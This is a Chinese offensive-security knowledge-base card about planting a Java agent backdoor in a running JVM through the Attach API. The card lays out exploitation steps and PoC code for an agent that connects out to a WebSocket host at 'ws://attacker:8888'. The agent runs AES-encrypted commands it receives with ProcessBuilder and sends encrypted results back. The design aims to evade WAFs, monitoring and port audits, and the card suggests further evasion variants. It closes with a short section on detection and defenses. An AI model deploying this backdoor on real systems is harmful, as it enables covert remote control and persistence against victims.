---
id: web-java-classloader-agent-websocket-encrypted-c2-backdoor
title: Java Agent 注入 WebSocket 加密 C2 后门：VirtualMachine.attach + loadAgent 在运行中 JVM 内起外连客户端，AES 加密 JSON 命令与结果伪装业务流量
type: scenario
domain: web
path: web/java/classloader
technique: java-agent-attach-websocket-aes-c2-backdoor
tags:
- java
- agent
- attach
- instrumentation
- websocket
- c2
- persistence
- defense-evasion
- aes
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1021
  verified_at: '2026-12-10T02:30:31+08:00'
  notes: 已对照原文与全部7张图核对：VirtualMachine.attach+loadAgent、WSManager AES+Base64、CommandHandler 解密 JSON 后 ProcessBuilder 执行、shade 打包 Manifest、反序列化链拓展与防御项均与原文一致；补读图片 7/7，02 为明文 /send?cmd=ipconfig 触发，04 为密文回传帧，06/07 注入成功，09 命令回显，10/11 云沙箱判定安全。注意原文称发送命令时为明文，而 CommandHandler 代码按解密处理，表述略不一致；PoC 中 agentmain 为按机制补写（原文未给出该类源码），保留 confidence medium。
url: /docs/web/java/classloader/web-java-classloader-agent-websocket-encrypted-c2-backdoor/
draft: false
kb_aliases:
- Agent 注入 WebSocket C2
- VirtualMachine.attach loadAgent 后门
- agentmain 权限维持
- AES 加密 WebSocket 命令执行
- 外连式内存后门
- WebSocket 伪装业务流量
---

## 一句话结论

已能在目标主机执行命令/同用户操作时，可写一个 Java Agent JAR（`Agent-Class`=agentmain），用 Attach API `VirtualMachine.attach(pid).loadAgent(agentPath)` 动态挂载到**运行中的**业务 JVM：agentmain 内启动一个 Java-WebSocket 客户端主动外连攻击者，服务端下发 Base64(AES(JSON)) 形式的 `{"type":"exec","payload":"..."}`，agent 用 `ProcessBuilder` 执行并把结果 AES 加密回传——不开监听端口、不走 HTTP 请求-响应，长连接混在业务 WebSocket 流量里，形成比落地内存马更难查杀、更能穿过 WAF 的加密 C2 权限维持通道。

## 原理

- **Agent 机制**：JVM 提供 `premain`（启动时）与 `agentmain`（运行时）两个入口，`Instrumentation` 实例可修改类字节码；`VirtualMachine.attach(pid)` 连接目标 JVM（同用户/同主机通常可用），`loadAgent(jar)` 让目标进程加载 JAR 并调用 `Agent-Class` 的 `agentmain`——不需要重启业务、不改源码，适合权限维持。
- **为什么选 WebSocket 外连**：
  - 落地内存马（filter/servlet/request 型）要拦截入站请求，特征明显且易被 RASP/查杀；Agent 起一个**出站** WebSocket 客户端，受害进程不开放新端口，扫描与端口审计看不到监听。
  - WebSocket 长连接与聊天/推送等业务流量同构；把命令与结果包成 JSON 再 AES 加密 + Base64，payload 在流量里看不出 `exec`/命令特征，绕开基于 HTTP 内容的 WAF 检测。
  - 若目标本就有 WebSocket 业务，还可以复用现有连接/通道，进一步隐藏；也可把 agent 的功能嵌入正常业务类（如 WSManager 之类命名）降低人工排查疑点。
- **实现结构**（原文代码）：`WSManager` 持有客户端并负责 `AES.encrypt(plaintext)` + Base64 发送；`WSClient extends WebSocketClient` 在 `onMessage` 把收到的密文交给 `CommandHandler.handle`；`CommandHandler` 先 `AES.decrypt(Base64.decode(msg))` 得到 JSON，取 `type/payload`，`exec` 分支用 `ProcessBuilder(payload.split(" "))` 执行、合并 stderr 读取输出，再封成 `{"type":"result","payload":结果}` 经 `WSManager.sendEncrypted` 加密回传。密钥硬编码在 agent 内（原文 `1234567890abcdef`），服务端用同一密钥。
- **打包**：maven-shade-plugin 打 fat jar，Manifest 写入 `Premain-Class/Agent-Class/Can-Redefine-Classes/Can-Retransform-Classes`，把 tyrus/json/Java-WebSocket 等依赖一并打包，保证注入后在目标 classpath 之外也能自足运行。
- **危害**：获得命令执行与持久化通道；流量形态与业务 WebSocket 一致且内容加密，常规流量设备与 WAF 难以识别；结合 Agent 的字节码能力（原文拓展提到可改用反序列化链 CC/TemplatesImpl/JdbcRowSetImpl 代替直接 `ProcessBuilder`）可进一步规避命令执行监控。
- **前提与边界**：Attach API 需与目标 JVM 同用户或具备相应权限（Linux 上依赖 `/tmp/.java_pid<pid>` 与 attach 机制可用）；JDK9+ 有 attach 限制需 `-Djdk.attach.allowAttachSelf` 等条件；禁用 attach/tools 后不可用。原文在本地/测试环境演示，真实环境需相应权限。

## 触发条件

- 已获取目标主机命令执行或与 Java 进程同用户的权限，能调用 `VirtualMachine.attach`（有 JDK 的 attach 能力，tools.jar/libattach 未被移除）。
- 目标 JVM 可出站访问攻击者 WebSocket 服务（常见 80/443/自定义端口）；企业没对 WebSocket 长连接做内容审计。
- 攻击者能上传/落地 agent JAR 或通过已有文件写入通道投放。
- 业务 JVM 未启用禁止 attach 的加固（`-XX:+DisableAttachMechanism`、移除 libattach 等）。

## 利用步骤

1. 编写 agent：实现 `agentmain(String, Instrumentation)`，在其中 `new WSClient(new URI("ws://attacker:port"))` 并 `connect()`；用 shade 插件打 fat jar，Manifest 声明 `Agent-Class` 等属性。
2. 把 agent JAR 投放到目标主机可读路径（上传/已有文件写）。
3. 在能执行 Java 代码的上下文（同用户 shell 的 jrunscript/自写小工具，或通过已拿到的 webshell 起 JVM）执行：
   ```java
   VirtualMachine vm = VirtualMachine.attach(pid);
   vm.loadAgent(agentPath);
   ```
4. 攻击者监听 WebSocket 服务；agent 上线后，下发 `Base64(AES({"type":"exec","payload":"id"}))`。
5. agent 解密执行，加密回传 `{"type":"result","payload":"uid=..."}`；后续命令同通道循环。
6. 收尾：保持长连接心跳；如需规避命令执行监控，可换反序列化/模板链执行（原文拓展），或复用业务已有 WebSocket 通道传数据。

## PoC

```java
// agent 主类（Manifest: Agent-Class: org.example.MyAgent）
public static void agentmain(String args, Instrumentation inst) {
    try {
        WSClient client = new WSClient(new URI("ws://attacker:8888"));
        client.connect();
    } catch (Exception ignored) {}
}
```

```java
// 命令处理：AES 解密 JSON -> ProcessBuilder 执行 -> 加密回传
String json = AES.decrypt(Base64.getDecoder().decode(msg), "1234567890abcdef");
JSONObject obj = new JSONObject(json);
if ("exec".equals(obj.getString("type"))) {
    ProcessBuilder pb = new ProcessBuilder(obj.getString("payload").split(" "));
    pb.redirectErrorStream(true);
    String result = new BufferedReader(new InputStreamReader(pb.start().getInputStream()))
            .lines().collect(Collectors.joining("\n"));
    JSONObject res = new JSONObject();
    res.put("type", "result"); res.put("payload", result);
    WSManager.sendEncrypted(res.toString());   // AES + Base64 发送
}
```

```text
# 挂载
VirtualMachine vm = VirtualMachine.attach(pid); vm.loadAgent(agentPath);
# 流量形态：WebSocket 长连接，帧内容为 Base64 密文，JSON 结构只在解密后可见
```

## 变体与关联

- 与 [[web-java-classloader-java-attach-agentmain-sigquit-load-instrument-rce]]：该卡讲无 Java 客户端时手工 `.attach_pid`+SIGQUIT 触发 Attach Listener 的入口；本卡讲拿到 attach 能力后 agent 内做什么（外连加密 C2）。
- 与 [[web-java-classloader-agent-httpservlet-jar-loader]]：同为 Agent 注入后的能力植入，该卡改 `HttpServlet.service` 做远程类加载（入站请求型），本卡是出站 WebSocket C2（无监听端口）。
- 与 [[web-java-classloader-fileless-agent-memshell-jvmti-can-redefine-patch]]、[[web-java-classloader-agent-asm-framework-filter-memshell]]：同属 Agent 内存马族，但那两卡依赖 redefineClasses/ASM 改宿主类响应请求，本卡用独立长连接线程执行命令，不依赖请求入口。
- 变体：命令执行可换 CC 链/TemplatesImpl/JdbcRowSetImpl 反序列化（原文拓展）；通道可换 MQTT/gRPC/自定义 TCP 或复用业务 WebSocket；加密可换非对称/会话密钥。
- 边界：无 attach 权限、disableAttachMechanism、出站受限、WebSocket 被深度解密审计时失效；agent 需自包含依赖。

## 检测与防御

- 检测：JVM 启动参数/运行期出现 attach 行为（`/tmp/.java_pid*` 创建、`jcmd/jattach` 痕迹）；进程向陌生地址发起 WebSocket 长连接且帧内容为 Base64 高熵数据；agent JAR 落地与 `Agent-Class` manifest 特征；业务 JVM 加载非预期的 agent jar/类。
- 防御：`-XX:+DisableAttachMechanism` 或 `-Djdk.attach.allowAttachSelf=false`，移除 tools.jar/libattach；限制对业务主机的同用户执行与文件投放；出站只放行白名单域名/端口并审计 WebSocket 长连接；对 JVM 加载 agent、临时 jar 与高熵出站流量告警；RASP 监控 Instrumentation/attach。
